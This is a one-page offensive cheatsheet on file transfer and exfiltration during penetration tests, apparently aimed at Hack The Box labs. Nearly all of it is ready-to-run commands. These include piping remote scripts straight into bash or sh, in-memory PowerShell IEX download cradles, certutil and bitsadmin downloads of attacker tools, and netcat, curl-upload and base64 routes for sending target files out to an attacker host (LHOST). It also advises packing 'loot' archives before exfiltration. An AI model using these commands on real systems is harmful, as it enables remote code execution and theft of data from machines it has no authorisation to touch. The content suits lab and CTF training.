# File Transfer & Exfiltration — One-Page Cheatsheet

Assumes `LHOST` = tun0 IP. Run HTTP server from the directory you want to share:

```bash
serve 8000          # python3 -m http.server 8000 --bind 0.0.0.0
```

---

## Attacker → Target (Linux)

```bash
# wget
wget http://LHOST:8000/file -O /tmp/file

# curl
curl -s http://LHOST:8000/file -o /tmp/file

# curl | bash (run a script without saving)
curl -s http://LHOST:8000/script.sh | bash

# wget | bash
wget -qO- http://LHOST:8000/script.sh | bash

# Netcat push (attacker sends file)
nc -lvnp 8000 < file          # attacker
nc LHOST 8000 > file          # target

# Base64 (small files, pasted through a webshell/command injection)
base64 -w0 file               # attacker encodes
echo '<B64>' | base64 -d > file   # target decodes
```

## Attacker → Target (Windows)

```cmd
:: certutil
certutil -urlcache -split -f http://LHOST:8000/file.exe C:\Windows\Temp\file.exe

:: BITSAdmin
bitsadmin /transfer job1 /download /priority normal http://LHOST:8000/file.exe C:\Windows\Temp\file.exe

:: PowerShell
powershell -nop -c "Invoke-WebRequest -Uri http://LHOST:8000/file.exe -OutFile C:\Windows\Temp\file.exe"
powershell -nop -c "(New-Object Net.WebClient).DownloadFile('http://LHOST:8000/file.exe','C:\Windows\Temp\file.exe')"
powershell -nop -c "iwr http://LHOST:8000/file.exe -OutFile C:\Windows\Temp\file.exe"
```

### Windows over SMB (impacket)

```bash
impacket-smbserver share "$(pwd)" -smb2support
# If Windows blocks guest auth:
impacket-smbserver share "$(pwd)" -smb2support -user htb -password 'Passw0rd!'
```

```cmd
net use \\LHOST\share /user:htb Passw0rd!
copy \\LHOST\share\nc.exe C:\Windows\Temp\nc.exe
dir \\LHOST\share
```

### PowerShell in-memory download (no file dropped)

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://LHOST:8000/tool.ps1')
```

### Base64 decode on Windows

```powershell
[IO.File]::WriteAllBytes('C:\Temp\file.exe',[Convert]::FromBase64String('<B64>'))
```

```cmd
certutil -decode encoded.txt file.exe
```

---

## Target → Attacker (Linux)

```bash
# Netcat push (target sends file)
nc LHOST 9000 < file          # target
nc -lvnp 9000 > file          # attacker

# curl POST to an upload server (attacker: pipx install uploadserver; uploadserver 8000)
curl -X POST http://LHOST:8000/upload -F "file=@/path/file"     # target

# Through a shell command
base64 -w0 /path/file         # copy output into local: echo '<B64>' | base64 -d > file
```

## Target → Attacker (Windows)

```powershell
# POST to uploadserver via PowerShell
Invoke-WebRequest -Uri http://LHOST:8000/upload -Method POST -InFile C:\Temp\file

# Base64 print
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Temp\file'))
```

```cmd
certutil -encode C:\Temp\file C:\Temp\file.b64
type C:\Temp\file.b64
```

---

## Over SSH / SCP / SFTP

```bash
scp -i id_rsa file $U@$TARGET:/tmp/file
scp -i id_rsa $U@$TARGET:/tmp/file ./local-file
scp -r -i id_rsa ./folder $U@$TARGET:/tmp/folder

sftp -i id_rsa $U@$TARGET
# put localfile /tmp/remote
# get /tmp/remote localfile
```

From an SSH shell on the target, you can also push to you if the target can reach `$LHOST`:

```bash
scp file $LHOST:/tmp/ 2>/dev/null || true   # usually blocked without SSH server on attacker
```

Prefer `nc`/HTTP upload from target when SSH server is not running locally.

---

## Serving Tools: Typical HTB Flow

```bash
# 1) Create http dir with tools
mkdir -p ~/tools/linux ~/tools/windows

# Linux target
curl -s http://$LHOST:8000/linpeas.sh | sh

# Windows target
certutil -urlcache -split -f http://$LHOST:8000/winPEASx64.exe C:\Windows\Temp\wp.exe
C:\Windows\Temp\wp.exe
```

Start the server:

```bash
cd ~/tools/linux && serve 8000        # Linux tools
cd ~/tools/windows && serve 8001      # Windows tools (use second tmux window)
```

---

## Notes & Troubleshooting

- If the target cannot reach `$LHOST`, you are probably using the wrong interface or an internal host without a route. See [08-pivoting.md](../docs/08-pivoting.md).
- `impacket-smbserver` guest access fails on hardened Windows; always pass `-user`/`-password` and `net use` with creds.
- Downloaded files from the internet may need executable bit: `chmod +x file`.
- On Linux targets, put tools in `/tmp` or `/dev/shm`; avoid cluttering the web root.
- Large files: compress first (`tar czf loot.tgz dir/`, `zip -r loot.zip dir/`) before exfil.
- Large binary via webshell: split into base64 chunks or use `curl` from the target to your upload server.
